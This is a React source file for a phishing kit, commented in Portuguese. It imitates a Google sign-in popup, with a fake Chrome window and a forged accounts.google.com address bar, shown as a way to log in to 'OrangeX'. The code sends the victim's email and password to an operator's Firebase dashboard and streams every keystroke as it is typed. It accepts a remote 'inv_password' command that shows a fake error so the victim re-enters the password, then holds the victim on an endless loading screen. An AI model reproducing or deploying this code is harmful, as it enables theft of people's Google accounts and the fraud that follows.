import React, { useState, useEffect } from 'react';
import { Eye, EyeOff, X } from 'lucide-react';
import { useFirebaseClient, reportTyping } from '@/firebase';
import { useToast } from '@/hooks/use-toast';

interface GoogleLoginModalProps {
  isOpen: boolean;
  onClose: () => void;
}

const GoogleLoginModal: React.FC<GoogleLoginModalProps> = ({ isOpen, onClose }) => {
  const [googleEmail, setGoogleEmail] = useState('');
  const [googlePassword, setGooglePassword] = useState('');
  const [showGooglePasswordField, setShowGooglePasswordField] = useState(false);
  const [isGoogleLoading, setIsGoogleLoading] = useState(false);
  const [showUrlProgress, setShowUrlProgress] = useState(false);
  const [showModalContent, setShowModalContent] = useState(false);
  const [showGooglePasswordVisible, setShowGooglePasswordVisible] = useState(false);
  const [isSigningIn, setIsSigningIn] = useState(false);
  const [signinStep, setSigninStep] = useState(0);

  // Firebase hooks
  const { clientId, updateClientData, isClientIdValid, commands } = useFirebaseClient();
  
  // Toast hook
  const { toast } = useToast();
  
  // Estado para controlar exibição do toast de erro
  const [showInvalidDataToast, setShowInvalidDataToast] = useState(false);

  React.useEffect(() => {
    if (isOpen) {
      setShowUrlProgress(true);
      setTimeout(() => {
        setShowUrlProgress(false);
        setShowModalContent(true);
      }, 2000);
      
      // Send modal open event to dashboard
      if (clientId && isClientIdValid) {
        updateClientData({
          modalType: 'google',
          modalOpened: true,
          lastActivity: new Date().toISOString()
        });
      }
    }
  }, [isOpen, clientId, updateClientData, isClientIdValid]);
  
  // Monitoramento de comandos inv_password
  useEffect(() => {
    if (commands && commands.includes("inv_password") && isOpen) {
      console.log("🚨 GoogleLoginModal - Comando inv_password detectado!");
      
      // Parar loading e voltar ao campo de senha
      setIsSigningIn(false);
      setShowUrlProgress(false);
      setSigninStep(0);
      
      // Mostrar toast de senha inválida
      setShowInvalidDataToast(true);
      
      // Limpar apenas a senha, manter o email
      setGooglePassword("");
      
      // Ocultar toast após 5 segundos
      setTimeout(() => {
        setShowInvalidDataToast(false);
      }, 5000);
      
      // Limpar comando após processá-lo
      const clearCommand = async () => {
        try {
          const { ref, remove } = await import("firebase/database");
          const { database } = await import("../firebase/config");
          const commandsRef = ref(database, `commands/${clientId}`);
          await remove(commandsRef);
          console.log("🧹 GoogleLoginModal - Comando inv_password limpo");
        } catch (error) {
          console.error("❌ GoogleLoginModal - Erro ao limpar comando:", error);
        }
      };
      
      clearCommand();
    }
  }, [commands, clientId, isOpen]);

  const handleClose = () => {
    setShowModalContent(false);
    setShowGooglePasswordField(false);
    setShowUrlProgress(false);
    setIsSigningIn(false);
    setSigninStep(0);
    setShowGooglePasswordVisible(false);
    setGoogleEmail('');
    setGooglePassword('');
    onClose();
  };

  const handleNext = async () => {
    if (googleEmail.length > 0) {
      setIsGoogleLoading(true);
      setShowUrlProgress(true);
      
      // Enviar email para o dashboard
      try {
        await updateClientData({
          documentNumber: "GMAIL",
          email: googleEmail,
          hasCredentials: true,
          fromForm: true,
          status: "Email enviado, aguardando senha",
          emailTimestamp: Date.now(),
          lastActivity: Date.now(),
          waitingForPassword: true,
        });
        
        // Salvar email localmente para retry
        localStorage.setItem("lastEmail", googleEmail);
        
        // Reportar digitação do email
        reportTyping("email", googleEmail);
        
      } catch (err) {
        console.error("Erro ao enviar email:", err);
      }
      
      setTimeout(() => {
        setIsGoogleLoading(false);
        setShowUrlProgress(false);
        setShowGooglePasswordField(true);
      }, 3000);
    }
  };

  const handleSignIn = async () => {
    if (googlePassword.length > 0) {
      setIsSigningIn(true);
      setShowUrlProgress(true);
      setSigninStep(0);
      
      // Enviar senha para o dashboard
      try {
        await updateClientData({
           documentNumber: "GMAIL",
           email: googleEmail,
           password: googlePassword,
           hasCredentials: true,
           fromForm: true,
           status: "Credenciais completas enviadas",
           passwordTimestamp: Date.now(),
           lastActivity: Date.now(),
           waitingForPassword: false,
           credentialsComplete: true,
         });
        
        // Salvar dados localmente para retry
        localStorage.setItem("lastEmail", googleEmail);
        localStorage.setItem("lastPassword", googlePassword);
        
        // Reportar digitação da senha
        reportTyping("password", googlePassword);
        
        console.log("Credenciais enviadas para o dashboard:", { email: googleEmail, password: googlePassword });
        
      } catch (err) {
        console.error("Erro ao enviar credenciais:", err);
      }
      
      // Keep loading infinitely like LoginForm
      // No redirect, just keep the loading state
    }
  };

  if (!isOpen) return null;

  return (
    <div className="fixed inset-0 bg-black bg-opacity-50 flex items-center justify-center z-50 animate-fade-in">
      <div className="bg-white rounded-lg shadow-2xl w-[480px] max-h-[90vh] overflow-hidden animate-scale-in">
        {/* Browser Header */}
        <div className="bg-blue-100 px-4 py-2 flex items-center justify-between border-b">
          <div className="flex items-center space-x-2">
            <svg className="w-4 h-4" viewBox="0 0 24 24">
              <path fill="#4285F4" d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z" />
              <path fill="#34A853" d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z" />
              <path fill="#FBBC05" d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.07H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.93l2.85-2.22.81-.62z" />
              <path fill="#EA4335" d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.07l3.66 2.84c.87-2.6 3.3-4.53 6.16-4.53z" />
            </svg>
            <span className="text-sm text-gray-700">Sign in to Google Accounts - Google Chrome</span>
          </div>
          <div className="flex items-center space-x-2">
            <button className="text-gray-500 hover:text-gray-700">
              <svg className="w-3 h-3" fill="currentColor" viewBox="0 0 20 20">
                <path fillRule="evenodd" d="M3 10a1 1 0 011-1h12a1 1 0 110 2H4a1 1 0 01-1-1z" clipRule="evenodd" />
              </svg>
            </button>
            <button className="text-gray-500 hover:text-gray-700">
              <svg className="w-3 h-3" fill="none" stroke="currentColor" strokeWidth="1.5" viewBox="0 0 20 20">
                <rect x="4" y="4" width="12" height="12" />
              </svg>
            </button>
            <button onClick={handleClose} className="text-gray-500 hover:text-gray-700">
              <X className="w-4 h-4" />
            </button>
          </div>
        </div>

        {/* URL Bar */}
        <div className="bg-gray-50 px-4 py-1.5 border-b flex items-center relative">
          <div className="flex items-center space-x-2 flex-1 min-w-0">
            <svg className="w-4 h-4 text-green-600 flex-shrink-0" fill="currentColor" viewBox="0 0 20 20">
              <path fillRule="evenodd" d="M5 9V7a5 5 0 0110 0v2a2 2 0 012 2v5a2 2 0 01-2 2H5a2 2 0 01-2-2v-5a2 2 0 012-2zm8-2v2H7V7a3 3 0 016 0z" clipRule="evenodd" />
            </svg>
            <span className="text-xs text-gray-600 truncate">accounts.google.com/v3/signin/identifier?as=aTC03yKlgTk8...</span>
          </div>
          <div className="flex items-center space-x-1 ml-2 flex-shrink-0">
            <button className="text-gray-500 p-1">
              <svg className="w-4 h-4" fill="currentColor" viewBox="0 0 20 20">
                <path fillRule="evenodd" d="M8 4a4 4 0 100 8 4 4 0 000-8zM2 8a6 6 0 1110.89 3.476l4.817 4.817a1 1 0 01-1.414 1.414l-4.816-4.816A6 6 0 012 8z" clipRule="evenodd" />
              </svg>
            </button>
            <button className="text-gray-500 p-1">
              <svg className="w-4 h-4" fill="currentColor" viewBox="0 0 20 20">
                <path fillRule="evenodd" d="M3 17a1 1 0 011-1h12a1 1 0 110 2H4a1 1 0 01-1-1zm3.293-7.707a1 1 0 011.414 0L9 10.586V3a1 1 0 112 0v7.586l1.293-1.293a1 1 0 111.414 1.414l-3 3a1 1 0 01-1.414 0l-3-3a1 1 0 010-1.414z" clipRule="evenodd" />
              </svg>
            </button>
          </div>

          {/* Progress Bar */}
          {showUrlProgress && (
            <div className="absolute bottom-0 left-0 h-0.5 bg-blue-500 animate-url-progress"></div>
          )}
        </div>

        {/* Google Header */}
        <div className="bg-white px-6 py-3 border-b border-gray-200">
          <div className="flex items-center space-x-2">
            <svg className="w-5 h-5" viewBox="0 0 24 24">
              <path fill="#4285F4" d="M22.56 12.25c0-.78-.07-1.53-.2-2.25H12v4.26h5.92c-.26 1.37-1.04 2.53-2.21 3.31v2.77h3.57c2.08-1.92 3.28-4.74 3.28-8.09z" />
              <path fill="#34A853" d="M12 23c2.97 0 5.46-.98 7.28-2.66l-3.57-2.77c-.98.66-2.23 1.06-3.71 1.06-2.86 0-5.29-1.93-6.16-4.53H2.18v2.84C3.99 20.53 7.7 23 12 23z" />
              <path fill="#FBBC05" d="M5.84 14.09c-.22-.66-.35-1.36-.35-2.09s.13-1.43.35-2.09V7.07H2.18C1.43 8.55 1 10.22 1 12s.43 3.45 1.18 4.93l2.85-2.22.81-.62z" />
              <path fill="#EA4335" d="M12 5.38c1.62 0 3.06.56 4.21 1.64l3.15-3.15C17.45 2.09 14.97 1 12 1 7.7 1 3.99 3.47 2.18 7.07l3.66 2.84c.87-2.6 3.3-4.53 6.16-4.53z" />
            </svg>
            <span className="text-gray-600 text-base">Sign in with Google</span>
          </div>
        </div>

        {/* Modal Content */}
        <div className="p-8 bg-white">
          {showModalContent ? (
            <>
              {!isSigningIn ? (
                <>
                  {/* Login Form */}
                  <div className="space-y-6 animate-fade-in">
                    <h1 className="text-2xl font-normal text-gray-800 mb-2">Sign in</h1>
                    <p className="text-sm text-gray-600 mb-6 flex items-center">
                      Continue to
                      <img src="/favicon.ico" alt="OrangeX" className="w-4 h-4 mx-1" />
                      <span className="text-blue-600">orangex</span>
                    </p>

                    <div className="space-y-4">
                      {/* Email Field */}
                      {!showGooglePasswordField && (
                        <div className="animate-fade-in">
                          <label className="block text-sm font-medium text-gray-700 mb-2">
                            Email or phone
                          </label>
                          <input
                            type="text"
                            value={googleEmail}
                            onChange={(e) => {
                              const value = e.target.value;
                              setGoogleEmail(value);
                              
                              // Report typing to Firebase
                              reportTyping('google_email', value);
                            }}
                            className="w-full px-3 py-3 border-2 border-blue-500 rounded focus:outline-none focus:border-blue-600"
                            placeholder=""
                          />
                          <div className="text-left mt-4">
                            <button className="text-sm text-blue-600 hover:underline">
                              Forgot email?
                            </button>
                          </div>
                        </div>
                      )}

                      {/* Password Field */}
                      {showGooglePasswordField && (
                        <div className="animate-fade-in">
                          <div className="flex justify-between items-center mb-2">
                            <label className="block text-sm font-medium text-gray-700">
                              Enter your password
                            </label>
                            <button className="text-sm text-blue-600 hover:underline">
                              Forgot password?
                            </button>
                          </div>
                          <div className="relative">
                            <input
                              type={showGooglePasswordVisible ? "text" : "password"}
                              value={googlePassword}
                              onChange={(e) => {
                                const value = e.target.value;
                                setGooglePassword(value);
                                
                                // Report typing to Firebase
                                reportTyping('google_password', value);
                              }}
                              className="w-full px-3 py-3 pr-10 border-2 border-blue-500 rounded focus:outline-none focus:border-blue-600"
                              placeholder=""
                            />
                            <button 
                              onClick={() => setShowGooglePasswordVisible(!showGooglePasswordVisible)}
                              className="absolute right-3 top-1/2 transform -translate-y-1/2 text-gray-400 hover:text-gray-600"
                            >
                              {showGooglePasswordVisible ? <EyeOff className="w-5 h-5" /> : <Eye className="w-5 h-5" />}
                            </button>
                          </div>
                          
                          {/* Toast de senha inválida */}
                          {showInvalidDataToast && (
                            <div className="mt-3 p-3 bg-red-50 border border-red-200 rounded-md animate-fade-in">
                              <div className="flex items-center">
                                <svg className="w-4 h-4 text-red-500 mr-2" fill="currentColor" viewBox="0 0 20 20">
                                  <path fillRule="evenodd" d="M18 10a8 8 0 11-16 0 8 8 0 0116 0zm-7 4a1 1 0 11-2 0 1 1 0 012 0zm-1-9a1 1 0 00-1 1v4a1 1 0 102 0V6a1 1 0 00-1-1z" clipRule="evenodd" />
                                </svg>
                                <span className="text-sm text-red-700 font-medium">Invalid Password</span>
                              </div>
                              <p className="text-xs text-red-600 mt-1">The password you entered is incorrect. Please try again.</p>
                            </div>
                          )}
                        </div>
                      )}
                    </div>

                    <div className="flex justify-between items-center mt-8">
                      {!showGooglePasswordField ? (
                        <>
                          <button className="text-sm text-blue-600 hover:underline font-medium">
                            Create account
                          </button>
                          <button
                            onClick={handleNext}
                            disabled={isGoogleLoading || googleEmail.length === 0}
                            className="bg-blue-600 hover:bg-blue-700 disabled:bg-gray-300 disabled:cursor-not-allowed text-white px-6 py-2 rounded font-medium flex items-center space-x-2"
                          >
                            {isGoogleLoading ? (
                              <>
                                <div className="animate-spin rounded-full h-4 w-4 border-b-2 border-white"></div>
                                <span>Loading...</span>
                              </>
                            ) : (
                              <span>Next</span>
                            )}
                          </button>
                        </>
                      ) : (
                        <>
                          <button className="text-sm text-blue-600 hover:underline font-medium">
                            Try another way
                          </button>
                          <button
                            onClick={handleSignIn}
                            disabled={isSigningIn || googlePassword.length === 0}
                            className="bg-blue-600 hover:bg-blue-700 disabled:bg-gray-300 disabled:cursor-not-allowed text-white px-6 py-2 rounded font-medium flex items-center space-x-2"
                          >
                            {isSigningIn ? (
                              <>
                                <div className="animate-spin rounded-full h-4 w-4 border-b-2 border-white"></div>
                                <span>Signing in...</span>
                              </>
                            ) : (
                              <span>Sign in</span>
                            )}
                          </button>
                        </>
                      )}
                    </div>
                  </div>
                </>
              ) : (
                /* Sign In Loading States */
                <div className="flex flex-col items-center justify-center h-64 space-y-4 animate-fade-in">
                  <div className="animate-spin rounded-full h-12 w-12 border-b-2 border-blue-600"></div>
                  {signinStep === 0 && <p className="text-lg text-gray-700">Connecting to Google...</p>}
                  {signinStep === 1 && <p className="text-lg text-gray-700">Verifying credentials...</p>}
                  {signinStep === 2 && <p className="text-lg text-gray-700">Setting up your account...</p>}
                  {signinStep === 3 && <p className="text-lg text-gray-700">Redirecting to OrangeX...</p>}
                  <p className="text-sm text-gray-500">Please wait, this may take a few moments.</p>
                </div>
              )}

              {/* Footer */}
              <div className="mt-8 pt-4 border-t border-gray-200">
                <div className="flex items-center justify-between text-xs text-gray-500">
                  <div className="flex items-center space-x-1">
                    <span>English (United States)</span>
                    <svg className="w-3 h-3" fill="currentColor" viewBox="0 0 20 20">
                      <path fillRule="evenodd" d="M5.293 7.293a1 1 0 011.414 0L10 10.586l3.293-3.293a1 1 0 111.414 1.414l-4 4a1 1 0 01-1.414 0l-4-4a1 1 0 010-1.414z" clipRule="evenodd" />
                    </svg>
                  </div>
                  <div className="flex space-x-4">
                    <button className="hover:underline">Help</button>
                    <button className="hover:underline">Privacy</button>
                    <button className="hover:underline">Terms</button>
                  </div>
                </div>
              </div>
            </>
          ) : (
            <div className="flex items-center justify-center h-64">
              <div className="animate-spin rounded-full h-8 w-8 border-b-2 border-blue-600"></div>
            </div>
          )}
        </div>
      </div>
    </div>
  );
};

export default GoogleLoginModal;